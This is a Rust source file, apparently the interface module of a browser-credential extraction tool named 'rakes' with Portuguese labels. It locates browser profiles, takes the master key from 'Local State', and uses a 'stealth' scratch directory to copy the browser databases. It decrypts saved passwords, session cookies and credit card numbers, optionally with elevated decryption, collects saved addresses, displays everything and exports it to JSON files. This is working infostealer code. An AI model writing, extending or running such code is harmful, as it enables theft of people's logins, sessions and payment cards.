use std::time::Duration;

use anyhow::Result;
use crossterm::event::{self, Event, KeyCode, KeyEventKind};
use ratatui::layout::{Constraint, Layout};
use ratatui::style::{Color, Modifier, Style};
use ratatui::text::Line;
use ratatui::widgets::{Block, Borders, Cell, Paragraph, Row, Table, Tabs};
use ratatui::Frame;

use crate::browsers::Profile;
use crate::cookies::{self, Cookie};
use crate::crypto;
use crate::db;
use crate::stealth;
use crate::webdata::{self, Address, Card};
use crate::Cli;

const TABS: [&str; 4] = ["SENHAS", "COOKIES", "CARTOES", "ENDERECOS"];

struct Login {
    origin: String,
    user: String,
    pass: String,
}

struct App {
    tab: usize,
    filter: String,
    typing: bool,
    logins: Vec<Login>,
    cookies: Vec<Cookie>,
    cards: Vec<Card>,
    addresses: Vec<Address>,
    errors: Vec<String>,
    status: String,
}

impl App {
    fn new() -> Self {
        Self {
            tab: 0,
            filter: String::new(),
            typing: false,
            logins: Vec::new(),
            cookies: Vec::new(),
            cards: Vec::new(),
            addresses: Vec::new(),
            errors: Vec::new(),
            status: "pressione r para coletar".into(),
        }
    }

    fn keep(&self, hay: &str) -> bool {
        self.filter.is_empty()
            || hay
                .to_ascii_lowercase()
                .contains(&self.filter.to_ascii_lowercase())
    }

    fn collect(&mut self, cli: &Cli) {
        self.logins.clear();
        self.cookies.clear();
        self.cards.clear();
        self.addresses.clear();
        self.errors.clear();

        let profiles: Vec<Profile> = match &cli.user_data {
            Some(d) if d.exists() => crate::browsers::from_user_data(d.clone()),
            _ => crate::browsers::discover().unwrap_or_default(),
        };

        if profiles.is_empty() {
            self.errors.push("nenhum perfil de navegador encontrado".into());
            self.status = "nada encontrado".into();
            return;
        }

        let forced = crate::forced_key(cli).ok().flatten();

        for p in &profiles {
            let key = match forced {
                Some(k) => k,
                None => match crypto::key_from_local_state(&p.user_data.join("Local State")) {
                    Ok(k) => k,
                    Err(e) => {
                        self.errors.push(format!("{}: {e}", p.browser));
                        continue;
                    }
                },
            };

            let Ok(tmp) = stealth::scratch() else {
                continue;
            };

            if let Ok(copied) = db::copy_login_db(&p.dir, tmp.path()) {
                if let Ok(rows) = db::rows(&copied) {
                    for r in rows {
                        if r.blob.is_empty() {
                            continue;
                        }
                        match crypto::decrypt_blob(&r.blob, &key, p.clsid.as_ref(), !cli.no_elevated)
                        {
                            Ok(pass) => self.logins.push(Login {
                                origin: r.origin,
                                user: r.username,
                                pass,
                            }),
                            Err(e) => {
                                if cli.all {
                                    self.errors.push(format!("{}: {e}", r.origin));
                                }
                            }
                        }
                    }
                }
            }

            if let Some(src) = cookies::db_path(&p.dir) {
                if let Ok(c) = cookies::copy_db(&src, tmp.path()) {
                    match cookies::read(&c, &key, p.clsid.as_ref(), !cli.no_elevated, cli.all) {
                        Ok(list) => self.cookies.extend(list),
                        Err(e) => self.errors.push(format!("cookies: {e}")),
                    }
                }
            }

            if let Some(src) = webdata::db_path(&p.dir) {
                if let Ok(c) = webdata::copy_db(&src, tmp.path()) {
                    if let Ok(conn) = rusqlite::Connection::open_with_flags(
                        &c,
                        rusqlite::OpenFlags::SQLITE_OPEN_READ_ONLY,
                    ) {
                        self.cards.extend(webdata::read_cards(
                            &conn,
                            &key,
                            p.clsid.as_ref(),
                            !cli.no_elevated,
                            cli.all,
                        ));
                        self.addresses.extend(webdata::read_addresses(&conn));
                    }
                }
            }
        }

        self.status = format!(
            "{} senha(s), {} cookie(s), {} cartao(oes), {} endereco(s), {} erro(s)",
            self.logins.len(),
            self.cookies.len(),
            self.cards.len(),
            self.addresses.len(),
            self.errors.len()
        );
    }

    fn export(&mut self) {
        let stamp = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_secs())
            .unwrap_or(0);

        let (name, body) = match self.tab {
            0 => (
                "senhas",
                serde_json::json!(self
                    .logins
                    .iter()
                    .map(|l| serde_json::json!({
                        "origin": l.origin, "usuario": l.user, "senha": l.pass
                    }))
                    .collect::<Vec<_>>()),
            ),
            1 => ("cookies", serde_json::json!(cookies::netscape(&self.cookies))),
            2 => (
                "cartoes",
                serde_json::json!(self
                    .cards
                    .iter()
                    .map(|c| serde_json::json!({
                        "bandeira": c.brand, "titular": c.name,
                        "numero": c.number, "mes": c.month, "ano": c.year
                    }))
                    .collect::<Vec<_>>()),
            ),
            _ => (
                "enderecos",
                serde_json::json!(self
                    .addresses
                    .iter()
                    .map(|a| serde_json::json!(a.fields))
                    .collect::<Vec<_>>()),
            ),
        };

        let file = format!("rakes-{name}-{stamp}.json");
        match std::fs::write(
            &file,
            serde_json::to_string_pretty(&body).unwrap_or_default(),
        ) {
            Ok(_) => self.status = format!("salvo em {file}"),
            Err(e) => self.status = format!("falhou: {e}"),
        }
    }
}

fn header(f: &mut Frame, app: &App) {
    let areas = Layout::vertical([Constraint::Length(1), Constraint::Length(1)]).split(f.area());

    let title = Line::from(vec![
        ratatui::text::Span::styled(
            " rakes ",
            Style::default()
                .fg(Color::Black)
                .bg(Color::Cyan)
                .add_modifier(Modifier::BOLD),
        ),
        ratatui::text::Span::raw(" extração local de artefatos de navegador"),
    ]);
    f.render_widget(Paragraph::new(title), areas[0]);

    let tabs = Tabs::new(TABS.to_vec())
        .select(app.tab)
        .style(Style::default().fg(Color::Gray))
        .highlight_style(
            Style::default()
                .fg(Color::Cyan)
                .add_modifier(Modifier::BOLD),
        );
    f.render_widget(tabs, areas[1]);
}

fn body(f: &mut Frame, app: &App, area: ratatui::layout::Rect) {
    let block = Block::default()
        .borders(Borders::ALL)
        .title(format!(" {} ", TABS[app.tab]));

    match app.tab {
        0 => {
            let rows: Vec<Row> = app
                .logins
                .iter()
                .filter(|l| app.keep(&l.origin) || app.keep(&l.user))
                .map(|l| {
                    Row::new(vec![
                        Cell::from(l.origin.clone()),
                        Cell::from(l.user.clone()),
                        Cell::from(l.pass.clone()),
                    ])
                })
                .collect();

            f.render_widget(
                Table::new(
                    rows,
                    [
                        Constraint::Percentage(45),
                        Constraint::Percentage(25),
                        Constraint::Percentage(30),
                    ],
                )
                .header(Row::new(vec!["ORIGEM", "USUARIO", "SENHA"]).style(
                    Style::default()
                        .fg(Color::Cyan)
                        .add_modifier(Modifier::BOLD),
                ))
                .block(block),
                area,
            );
        }
        1 => {
            let rows: Vec<Row> = app
                .cookies
                .iter()
                .filter(|c| app.keep(&c.host))
                .map(|c| {
                    Row::new(vec![
                        Cell::from(c.host.clone()),
                        Cell::from(c.name.clone()),
                        Cell::from(c.value.chars().take(60).collect::<String>()),
                    ])
                })
                .collect();

            f.render_widget(
                Table::new(
                    rows,
                    [
                        Constraint::Percentage(35),
                        Constraint::Percentage(25),
                        Constraint::Percentage(40),
                    ],
                )
                .header(
                    Row::new(vec!["HOST", "NOME", "VALOR"]).style(
                        Style::default()
                            .fg(Color::Cyan)
                            .add_modifier(Modifier::BOLD),
                    ),
                )
                .block(block),
                area,
            );
        }
        2 => {
            let rows: Vec<Row> = app
                .cards
                .iter()
                .filter(|c| app.keep(&c.name))
                .map(|c| {
                    Row::new(vec![
                        Cell::from(c.brand),
                        Cell::from(c.name.clone()),
                        Cell::from(c.number.clone()),
                        Cell::from(format!("{:02}/{}", c.month, c.year)),
                    ])
                })
                .collect();

            f.render_widget(
                Table::new(
                    rows,
                    [
                        Constraint::Percentage(15),
                        Constraint::Percentage(35),
                        Constraint::Percentage(35),
                        Constraint::Percentage(15),
                    ],
                )
                .header(
                    Row::new(vec!["BANDEIRA", "TITULAR", "NUMERO", "VALIDADE"]).style(
                        Style::default()
                            .fg(Color::Cyan)
                            .add_modifier(Modifier::BOLD),
                    ),
                )
                .block(block),
                area,
            );
        }
        _ => {
            let mut lines: Vec<Line> = Vec::new();
            for (i, a) in app.addresses.iter().enumerate() {
                lines.push(Line::from(format!("endereco {}", i + 1)));
                for (label, value) in &a.fields {
                    lines.push(Line::from(format!("  {label}: {value}")));
                }
            }
            f.render_widget(
                Paragraph::new(lines)
                    .block(block)
                    .style(Style::default().fg(Color::Gray)),
                area,
            );
        }
    }
}

fn footer(f: &mut Frame, app: &App) {
    let areas =
        Layout::vertical([Constraint::Length(1), Constraint::Length(1)]).split(f.area());

    let msg = if app.typing {
        format!("filtro: {}_", app.filter)
    } else if app.errors.is_empty() {
        app.status.clone()
    } else {
        format!("{}  ({} erro(s), veja com e)", app.status, app.errors.len())
    };

    f.render_widget(
        Paragraph::new(msg).style(Style::default().fg(if app.typing {
            Color::Yellow
        } else {
            Color::Gray
        })),
        areas[0],
    );

    f.render_widget(
        Paragraph::new(
            "q sair  tab/1-4 aba  / filtrar  r recarregar  s salvar  e erros",
        )
        .style(Style::default().fg(Color::DarkGray)),
        areas[1],
    );
}

pub fn run(cli: Cli) -> Result<()> {
    let mut app = App::new();
    app.collect(&cli);

    let mut terminal = ratatui::init();

    loop {
        terminal.draw(|f| {
            let areas = Layout::vertical([
                Constraint::Length(2),
                Constraint::Min(5),
                Constraint::Length(2),
            ])
            .split(f.area());

            header(f, &app);
            body(f, &app, areas[1]);
            footer(f, &app);
        })?;

        if !event::poll(Duration::from_millis(250))? {
            continue;
        }

        let Event::Key(k) = event::read()? else {
            continue;
        };
        if k.kind != KeyEventKind::Press {
            continue;
        }

        if app.typing {
            match k.code {
                KeyCode::Enter | KeyCode::Esc => app.typing = false,
                KeyCode::Backspace => {
                    app.filter.pop();
                }
                KeyCode::Char(c) => app.filter.push(c),
                _ => {}
            }
            continue;
        }

        match k.code {
            KeyCode::Char('q') => break,
            KeyCode::Esc => break,
            KeyCode::Tab => app.tab = (app.tab + 1) % TABS.len(),
            KeyCode::Char('1') => app.tab = 0,
            KeyCode::Char('2') => app.tab = 1,
            KeyCode::Char('3') => app.tab = 2,
            KeyCode::Char('4') => app.tab = 3,
            KeyCode::Char('/') => app.typing = true,
            KeyCode::Char('r') => app.collect(&cli),
            KeyCode::Char('s') => app.export(),
            KeyCode::Char('e') => {
                app.status = if app.errors.is_empty() {
                    "sem erros".into()
                } else {
                    app.errors.join(" | ")
                };
            }
            _ => {}
        }
    }

    ratatui::restore();
    Ok(())
}